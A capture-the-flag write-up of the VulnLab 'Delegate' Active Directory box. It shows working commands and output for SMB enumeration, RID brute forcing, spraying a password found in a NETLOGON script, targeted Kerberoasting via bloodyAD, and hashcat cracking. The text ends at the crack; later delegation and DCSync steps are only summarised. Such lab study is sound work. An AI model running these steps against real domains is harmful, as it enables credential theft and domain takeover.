---
title: "Delegate"
description: "A VulnLab AD box chaining a guest-readable NETLOGON script credential, targeted Kerberoasting via GenericWrite, and SeEnableDelegationPrivilege abuse into an unconstrained-delegation coercion and DCSync."
date: 2026-11-20
platform: "VulnLab"
os: "Windows"
difficulty: "Medium"
techniques: ["RID brute force", "SMB share enumeration", "Password spraying", "BloodHound", "Targeted Kerberoasting", "bloodyAD", "SeEnableDelegationPrivilege abuse", "Machine account creation", "Unconstrained delegation", "ADIDNS record injection", "Authentication coercion", "krbrelayx", "DCSync"]
tags: ["active-directory", "kerberoasting", "unconstrained-delegation", "coercion", "dcsync"]
cover: ../../assets/images/delegate.png
coverAlt: "Delegate VulnLab"
---

**Target:**   `10.129.234.69`
**Domain:**   `delegate.vl`
**Date:**     November 2026
**Platform:** Vulnlab
## Executive Summary
This report documents the full compromise of the delegate.vl Active Directory domain. Guest SMB access allowed RID brute forcing of domain users and exposed a logon script in NETLOGON containing cleartext credentials for A.Briggs. BloodHound showed A.Briggs held GenericWrite over N.Thompson, which was abused for targeted Kerberoasting by setting an SPN and cracking the resulting hash, granting a WinRM foothold. N.Thompson held SeEnableDelegationPrivilege, so a new machine account was created, configured for unconstrained delegation with a matching DNS record and SPN, and the domain controller was coerced into authenticating to it; the captured DC TGT was used to DCSync the domain and authenticate as Administrator.

## Initial Recon

### Nmap Scan

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ cat Delegate.txt 
# Nmap 7.98 scan initiated Thu Nov 19 21:40:49 2026 as: /usr/lib/nmap/nmap -p- -Pn -sC -sV -A -T4 -vv -oN Delegate.txt 10.129.234.69
Nmap scan report for 10.129.234.69
Host is up, received user-set (0.060s latency).
Scanned at 2026-11-19 21:40:50 GMT for 194s
Not shown: 65508 filtered tcp ports (no-response)
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-11-19 21:55:58Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: delegate.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: delegate.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 127
3389/tcp  open  ms-wbt-server syn-ack ttl 127 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC1.delegate.vl
| Issuer: commonName=DC1.delegate.vl
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-11-18T21:52:00
| Not valid after:  2027-05-20T21:52:00
| MD5:     df9e 82e9 b634 bbdb 2268 8f4b 98b8 4081
| SHA-1:   2761 2295 e1c7 6f4f 5c04 66b4 fcb6 3030 f975 9607
| SHA-256: 8a3a e793 8ae2 537d 2a97 a1b7 0335 de44 efef 81bf 8937 7e5e 4961 01f7 0850 acf7
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQKF/JHEeZ9ZJPnw8IKf7PBTANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9EQzEuZGVsZWdhdGUudmwwHhcNMjYxMTE4MjE1MjAwWhcNMjcw
| NTIwMjE1MjAwWjAaMRgwFgYDVQQDEw9EQzEuZGVsZWdhdGUudmwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQCeFwxLBf+Bw3yyBKC7lfmnMhcrM3TSkZ/Y
| W3ApAei9YTyOmNVxAaBXoVtYtIeXh0GiRqZSoVoIM06B8qtaL/dYOH9nv2HNDhhv
| kUDqLXLnPC06s3guK0EIYM6OAGnac+HT2MLKkECNQk3kGn8ma8EbP0oD2WzLStC/
| yMnJVZxgCYzXM3+iAlB2zhsCo75Jvs+99hlbmNtjqtzyJ5gpXYndIcU2FZjbquPR
| GcqGiojndDFeIewKiDWFfp1Gr9/r0943sR9j+D+VwQ/T8S8plhHjoZE5rujBL6c+
| A5yhThbLTLm6oa+OACgy7EXTm4tgq5JwWyRb2YNp8NovR78Hdvz9AgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAcANAcHKZ+na/hxDuwId488Tq/bUIV2WWhzHZ4FoUmOVP/jhbxYJb1oth
| S60m5huAhrTBBCJIywo8cjwIt8bDqVnunWCZvPhEAN3iykdRt90xa5/cnES0NCe4
| 58hjpE9FaF2Z9L/HXfWLCmaQRvA0yXB94kccnTsLk+6F/stQMKXdG6Ua4luxpWbP
| r/7ipVZgr+6DGIuP3UO+Ovunc7RvgL4jV0zKZPgDql2lIple9bC/HskB7LFayKaI
| 1zAugoUkTdBLs58HpXJ8vN+FLEI47m6FIIp+0Q1tdJ1WlaC1EvujebIyHwWAuP2W
| 8xpVS98oniCHsJnhfSKsru1U+gqYhA==
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: DELEGATE
|   NetBIOS_Domain_Name: DELEGATE
|   NetBIOS_Computer_Name: DC1
|   DNS_Domain_Name: delegate.vl
|   DNS_Computer_Name: DC1.delegate.vl
|   DNS_Tree_Name: delegate.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-19T21:56:53+00:00
|_ssl-date: 2026-11-19T21:57:32+00:00; +13m31s from scanner time.
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
47001/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49675/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49682/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
50913/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
56204/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
65254/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|2012|2016 (89%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2022 (89%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.98%E=4%D=11/19%OT=53%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=6AFF6DA4%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=10C%TI=I%II=I%SS=S%TS=A)
SEQ(SP=106%GCD=1%ISR=109%TI=I%TS=A)
OPS(O1=M542NW8ST11%O2=M542NW8ST11%O3=M542NW8NNT11%O4=M542NW8ST11%O5=M542NW8ST11%O6=M542ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M542NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Uptime guess: 0.004 days (since Thu Nov 19 21:38:04 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=259 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 13m30s, deviation: 0s, median: 13m30s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 30710/tcp): CLEAN (Timeout)
|   Check 2 (port 14729/tcp): CLEAN (Timeout)
|   Check 3 (port 57962/udp): CLEAN (Timeout)
|   Check 4 (port 20354/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time: 
|   date: 2026-11-19T21:56:53
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 135/tcp)
HOP RTT      ADDRESS
1   94.97 ms 10.10.16.1
2   95.07 ms 10.129.234.69

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Nov 19 21:44:04 2026 -- 1 IP address (1 host up) scanned in 194.75 seconds
```

Adding hostsname to the local-host
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ cat /etc/hosts | grep '10.129.234.69'
10.129.234.69 DC1.delegate.vl delegate.vl
```

also we can update the clock-skew to the domain-dc
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ sudo ntpdate 10.129.234.69
2026-11-19 22:00:48.666469 (+0000) +811.024171 +/- 0.011844 10.129.234.69 s1 no-leap
CLOCK: time stepped by 811.024171
```

## SMB enumeration

The guest account is enabled which means we can enumerate the shares which doesnt have any non-default  share 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u "" -p ""
SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.69   445    DC1              [+] delegate.vl\: 

┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u "guest" -p ""
SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.69   445    DC1              [+] delegate.vl\guest: 

┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u "guest" -p "" --shares
SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.69   445    DC1              [+] delegate.vl\guest: 
SMB         10.129.234.69   445    DC1              [*] Enumerated shares
SMB         10.129.234.69   445    DC1              Share           Permissions     Remark
SMB         10.129.234.69   445    DC1              -----           -----------     ------
SMB         10.129.234.69   445    DC1              ADMIN$                          Remote Admin
SMB         10.129.234.69   445    DC1              C$                              Default share
SMB         10.129.234.69   445    DC1              IPC$            READ            Remote IPC
SMB         10.129.234.69   445    DC1              NETLOGON        READ            Logon server share 
SMB         10.129.234.69   445    DC1              SYSVOL          READ            Logon server share 
```

also we can try to enumerate the usernames by --rid-brute and save the username to an `.txt` file
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u "guest" -p "" --rid-brute 20000 | grep SidTypeUser | cut -d'\' -f2 | cut -d' ' -f1 | tee username.txt
Administrator
Guest
krbtgt
DC1$
A.Briggs
b.Brown
R.Cooper
J.Roberts
N.Thompson
```

then can we use spider_plus module to quickly to get the grasp of the default share
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u "guest" -p "" -M spider_plus
SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.69   445    DC1              [+] delegate.vl\guest: 
SPIDER_PLUS 10.129.234.69   445    DC1              [*] Started module spidering_plus with the following options:
SPIDER_PLUS 10.129.234.69   445    DC1              [*]  DOWNLOAD_FLAG: False
SPIDER_PLUS 10.129.234.69   445    DC1              [*]     STATS_FLAG: True
SPIDER_PLUS 10.129.234.69   445    DC1              [*] EXCLUDE_FILTER: ['print$', 'ipc$']
SPIDER_PLUS 10.129.234.69   445    DC1              [*]   EXCLUDE_EXTS: ['ico', 'lnk']
SPIDER_PLUS 10.129.234.69   445    DC1              [*]  MAX_FILE_SIZE: 50 KB
SPIDER_PLUS 10.129.234.69   445    DC1              [*]  OUTPUT_FOLDER: /home/penguin/.nxc/modules/nxc_spider_plus
SMB         10.129.234.69   445    DC1              [*] Enumerated shares
SMB         10.129.234.69   445    DC1              Share           Permissions     Remark
SMB         10.129.234.69   445    DC1              -----           -----------     ------
SMB         10.129.234.69   445    DC1              ADMIN$                          Remote Admin
SMB         10.129.234.69   445    DC1              C$                              Default share
SMB         10.129.234.69   445    DC1              IPC$            READ            Remote IPC
SMB         10.129.234.69   445    DC1              NETLOGON        READ            Logon server share 
SMB         10.129.234.69   445    DC1              SYSVOL          READ            Logon server share 
SPIDER_PLUS 10.129.234.69   445    DC1              [+] Saved share-file metadata to "/home/penguin/.nxc/modules/nxc_spider_plus/10.129.234.69.json".
SPIDER_PLUS 10.129.234.69   445    DC1              [*] SMB Shares:           5 (ADMIN$, C$, IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS 10.129.234.69   445    DC1              [*] SMB Readable Shares:  3 (IPC$, NETLOGON, SYSVOL)
SPIDER_PLUS 10.129.234.69   445    DC1              [*] SMB Filtered Shares:  1
SPIDER_PLUS 10.129.234.69   445    DC1              [*] Total folders found:  19
SPIDER_PLUS 10.129.234.69   445    DC1              [*] Total files found:    7
SPIDER_PLUS 10.129.234.69   445    DC1              [*] File size average:    1.15 KB
SPIDER_PLUS 10.129.234.69   445    DC1              [*] File size min:        22 B
SPIDER_PLUS 10.129.234.69   445    DC1              [*] File size max:        3.86 KB
```

then we can check the saved json file and see an user.dat file in `NETLOGON`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ cat /home/penguin/.nxc/modules/nxc_spider_plus/10.129.234.69.json
{
    "NETLOGON": {
        "users.bat": {
            "atime_epoch": "2023-08-26 13:54:29",
            "ctime_epoch": "2023-08-26 13:45:24",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "159 B"
        }                                                                                                                                                                            
    },                                                                                                                                                                               
    "SYSVOL": {                                                                                                                                                                      
        "delegate.vl/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/GPT.INI": {                                                                                                     
            "atime_epoch": "2023-09-09 15:10:32",                                                                                                                                    
            "ctime_epoch": "2023-08-26 10:39:30",                                                                                                                                    
            "mtime_epoch": "2023-10-01 10:08:32",                                                                                                                                    
            "size": "22 B"                                                                                                                                                           
        },                                                                                                                                                                           
        "delegate.vl/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf": {                                                            
            "atime_epoch": "2023-08-26 12:24:26",
            "ctime_epoch": "2023-08-26 10:39:30",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "1.07 KB"
        },
        "delegate.vl/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Registry.pol": {
            "atime_epoch": "2023-08-26 11:01:56",
            "ctime_epoch": "2023-08-26 11:01:56",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "2.73 KB"
        },
        "delegate.vl/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/GPT.INI": {
            "atime_epoch": "2023-09-09 15:10:32",
            "ctime_epoch": "2023-08-26 10:39:30",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "22 B"
        },
        "delegate.vl/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf": {
            "atime_epoch": "2023-09-09 12:17:20",
            "ctime_epoch": "2023-08-26 10:39:30",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "3.86 KB"
        },
        "delegate.vl/scripts/users.bat": {
            "atime_epoch": "2023-08-26 13:54:29",
            "ctime_epoch": "2023-08-26 13:45:24",
            "mtime_epoch": "2023-10-01 10:08:32",
            "size": "159 B"
        }
    }
}[ble: EOF]                      
```

Then we can authenticate as guest accound grab the file and inspect it
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ smbclient -U 'guest%' //10.129.234.69/NETLOGON
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Aug 26 13:45:24 2023
  ..                                  D        0  Sat Aug 26 10:45:45 2023
  users.bat                           A      159  Sat Aug 26 13:54:29 2023

                4652287 blocks of size 4096. 1128737 blocks available
smb: \> get users.bat 
getting file \users.bat of size 159 as users.bat (0.8 KiloBytes/sec) (average 0.8 KiloBytes/sec)
smb: \> exit
```

We got the credentials for the user A.Briggs
```bash

┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ cat users.bat 
rem @echo off
net use * /delete /y
net use v: \\dc1\development 

if %USERNAME%==A.Briggs net use h: \\fileserver\backups /user:Administrator P4ssw0rd1#123[
```

we can spray the password with `username.txt` file we used  collected from the rid-brute force
```bash

┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc smb 10.129.234.69 -u username.txt -p "P4ssw0rd1#123" --continue-on-success
SMB         10.129.234.69   445    DC1              [*] Windows Server 2022 Build 20348 x64 (name:DC1) (domain:delegate.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.69   445    DC1              [-] delegate.vl\Administrator:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\Guest:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\krbtgt:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\DC1$:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [+] delegate.vl\A.Briggs:P4ssw0rd1#123 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\b.Brown:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\R.Cooper:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\J.Roberts:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
SMB         10.129.234.69   445    DC1              [-] delegate.vl\N.Thompson:P4ssw0rd1#123 STATUS_LOGON_FAILURE 
```

### Mapping with Bloodhound

```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ bloodhound-ce-python -u A.Briggs  -p 'P4ssw0rd1#123' -d delegate.vl  -ns 10.129.234.69  -c All
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: delegate.vl
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc1.delegate.vl
INFO: Testing resolved hostname connectivity dead:beef::e352:fc19:fbb9:f568
INFO: Trying LDAP connection to dead:beef::e352:fc19:fbb9:f568
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc1.delegate.vl
INFO: Testing resolved hostname connectivity dead:beef::e352:fc19:fbb9:f568
INFO: Trying LDAP connection to dead:beef::e352:fc19:fbb9:f568
INFO: Found 9 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC1.delegate.vl
INFO: Done in 00M 11S
```
![Delegate screenshot 01](../../assets/images/delegate-01.png)


we have a genricwrite over `N.Thompson` to kerbroast the account we need to assign SPN on the other user , I am using bloodyAD here
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ bloodyAD --host 10.129.234.69  -d delegate.vl  -u 'A.Briggs' -p 'P4ssw0rd1#123' set object 'N.Thompson' servicePrincipalName -v 'cifs/service'
[+] N.Thompson's servicePrincipalName has been updated
```

then we can use NXC to kerberoast  the user
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc ldap 10.129.234.69 -u "A.Briggs" -p "P4ssw0rd1#123" --kerberoast output.txt
LDAP        10.129.234.69   389    DC1              [*] Windows Server 2022 Build 20348 (name:DC1) (domain:delegate.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.69   389    DC1              [+] delegate.vl\A.Briggs:P4ssw0rd1#123 
LDAP        10.129.234.69   389    DC1              [*] Skipping disabled account: krbtgt
LDAP        10.129.234.69   389    DC1              [*] Total of records returned 1
LDAP        10.129.234.69   389    DC1              [*] sAMAccountName: N.Thompson, memberOf: ['CN=delegation admins,CN=Users,DC=delegate,DC=vl', 'CN=Remote Management Users,CN=Builtin,DC=delegate,DC=vl'], pwdLastSet: 2023-09-09 16:17:16.247262, lastLogon: 2023-09-16 08:18:20.238500
LDAP        10.129.234.69   389    DC1              $krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl\N.Thompson*$f679cfd8eb3adc182c0498dfc1bdaa94$bef0288ff023284bd8afe98b920838f01d1a72a1f10a4a456bb4952531c0d2868ae9e59406df762686da9961feff4f27c98a58f21ba167ed927dca96c3004bba6c023263f99337588099a1fac70995f8b00a79664c96b180ba4701d605e3500f4e77fb86c7ea4257068ec045f3f87d06a8aa838332e10cf9b60eb0b68c7d61221537b2e636e2736d46e3cc63a54d6f68dc5141c08b545b105132f4739958ba5a4e241b97a391bdb0709042c5e53b41f9163a5f375d9e55b7368312193514671da14bc9439e7fcc8b3d7850158797aa30e5c083ff105f5267992317f8f0491da9051899f66c85d5ed7a949ef288325637cd1ccd08d970f9f0c27963b9de941bb6960e94d46131e96252b580c93067442d5aa15348486a69a407305e5c70e20c5c5651978b9cd325d9c611e564507b4db4373bd0e7c9b7c22ff3eaf5243aa8468b1bf5b754f6cec1ffa2303a4dfa54ab107b0a8304b582d9fdab91133197e09bc9f4b545e598510bafb47626effbcf5d4189a2d3048b66a1b443170338230403655c6e45bb7f52abb27da59e04df7360b3664df3a77ae4874584489a404f97f46d34f87d2d9da939401ae7424339ef2e716f874d134669fe0d7c2fbc00c214dbc94481fdb9f9a7c3e12f32cc73a046194769cf58985e3840c2605110d7834786a22505fc648aac1d14e2f9cdacb88b48c87736b0e8ff2f6f7ed1a9ec73268449f3b0ac2c5d11e6c551ea4f937d8b86010d986e083a52eb13934e222e97eefec5f5ebf9196f5e80091afd70b7556507d4338238e7e0d94dc9181e3e5635017d4359a653c537aaf098e4f821f96e8b334ed75ec2db033f40369cfefdbfad589910bd71db6c0ab9695d8ea8f451cc4f7b30fae5fd76bfc9125cfbfcf9e7d4726e07b7aca50d0e4f4e9b3de762184759c108dcc289fa2d95f3607ac2d15a5ed2204467ce3566409c18bb6239de4058d00f4059f9a59d2cf2d62380c0db9347318d766d2ffff827c224a55ce7a70eb6e337c47d9d087009be7f1b5d1297ccd8c9db18f5bf75722f08537acc8e6c5be7a08f8d68dea007f662fd2d285e9f91b66f30685aa85f1844164313524f7a5467518a73dcb60dfac4c82589399e7a464b5e9fd96a956eeb918a677d9c3fbecf5e7a425640c61ded3f9900cca602423097ffc435b201c885315b362ada0bb598dcbac98372f29c6637206eb065865a359102e6d31505c8d2c45061cf3f440772aa09574f6005f60e360fe38a73b2cbce2ca198d3a0bb5569f5d2c2c136268a4021e4a4565ea830423aeb132cce7722f1c7a79ce9d03bade2b73ce6709d02746e911292744131d4b6f88a7432cfea30dcaa649cdbee16182b5461cfc3ce2814650682f169ad3cbab0ed368e763ee2db540210b2f51bd78ca523884850209ca83085b7146dda5357c71d6989d52074d96c27b8a9a5bb47e9ac89 
```

then we can crack it with hashcat
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ hashcat output.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-skylake-avx512-11th Gen Intel(R) Core(TM) i5-1135G7 @ 2.40GHz, 2845/5691 MB (1024 MB allocatable), 8MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 514 MB (2571 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl\N.Thompson*$f679cfd8eb3adc182c0498dfc1bdaa94$bef0288ff023284bd8afe98b920838f01d1a72a1f10a4a456bb4952531c0d2868ae9e59406df762686da9961feff4f27c98a58f21ba167ed927dca96c3004bba6c023263f99337588099a1fac70995f8b00a79664c96b180ba4701d605e3500f4e77fb86c7ea4257068ec045f3f87d06a8aa838332e10cf9b60eb0b68c7d61221537b2e636e2736d46e3cc63a54d6f68dc5141c08b545b105132f4739958ba5a4e241b97a391bdb0709042c5e53b41f9163a5f375d9e55b7368312193514671da14bc9439e7fcc8b3d7850158797aa30e5c083ff105f5267992317f8f0491da9051899f66c85d5ed7a949ef288325637cd1ccd08d970f9f0c27963b9de941bb6960e94d46131e96252b580c93067442d5aa15348486a69a407305e5c70e20c5c5651978b9cd325d9c611e564507b4db4373bd0e7c9b7c22ff3eaf5243aa8468b1bf5b754f6cec1ffa2303a4dfa54ab107b0a8304b582d9fdab91133197e09bc9f4b545e598510bafb47626effbcf5d4189a2d3048b66a1b443170338230403655c6e45bb7f52abb27da59e04df7360b3664df3a77ae4874584489a404f97f46d34f87d2d9da939401ae7424339ef2e716f874d134669fe0d7c2fbc00c214dbc94481fdb9f9a7c3e12f32cc73a046194769cf58985e3840c2605110d7834786a22505fc648aac1d14e2f9cdacb88b48c87736b0e8ff2f6f7ed1a9ec73268449f3b0ac2c5d11e6c551ea4f937d8b86010d986e083a52eb13934e222e97eefec5f5ebf9196f5e80091afd70b7556507d4338238e7e0d94dc9181e3e5635017d4359a653c537aaf098e4f821f96e8b334ed75ec2db033f40369cfefdbfad589910bd71db6c0ab9695d8ea8f451cc4f7b30fae5fd76bfc9125cfbfcf9e7d4726e07b7aca50d0e4f4e9b3de762184759c108dcc289fa2d95f3607ac2d15a5ed2204467ce3566409c18bb6239de4058d00f4059f9a59d2cf2d62380c0db9347318d766d2ffff827c224a55ce7a70eb6e337c47d9d087009be7f1b5d1297ccd8c9db18f5bf75722f08537acc8e6c5be7a08f8d68dea007f662fd2d285e9f91b66f30685aa85f1844164313524f7a5467518a73dcb60dfac4c82589399e7a464b5e9fd96a956eeb918a677d9c3fbecf5e7a425640c61ded3f9900cca602423097ffc435b201c885315b362ada0bb598dcbac98372f29c6637206eb065865a359102e6d31505c8d2c45061cf3f440772aa09574f6005f60e360fe38a73b2cbce2ca198d3a0bb5569f5d2c2c136268a4021e4a4565ea830423aeb132cce7722f1c7a79ce9d03bade2b73ce6709d02746e911292744131d4b6f88a7432cfea30dcaa649cdbee16182b5461cfc3ce2814650682f169ad3cbab0ed368e763ee2db540210b2f51bd78ca523884850209ca83085b7146dda5357c71d6989d52074d96c27b8a9a5bb47e9ac89:KALEB_2341
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl\N.T...e9ac89
Time.Started.....: Thu Nov 19 22:25:17 2026 (5 secs)
Time.Estimated...: Thu Nov 19 22:25:22 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  2442.1 kH/s (2.67ms) @ Accel:1024 Loops:1 Thr:1 Vec:16
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
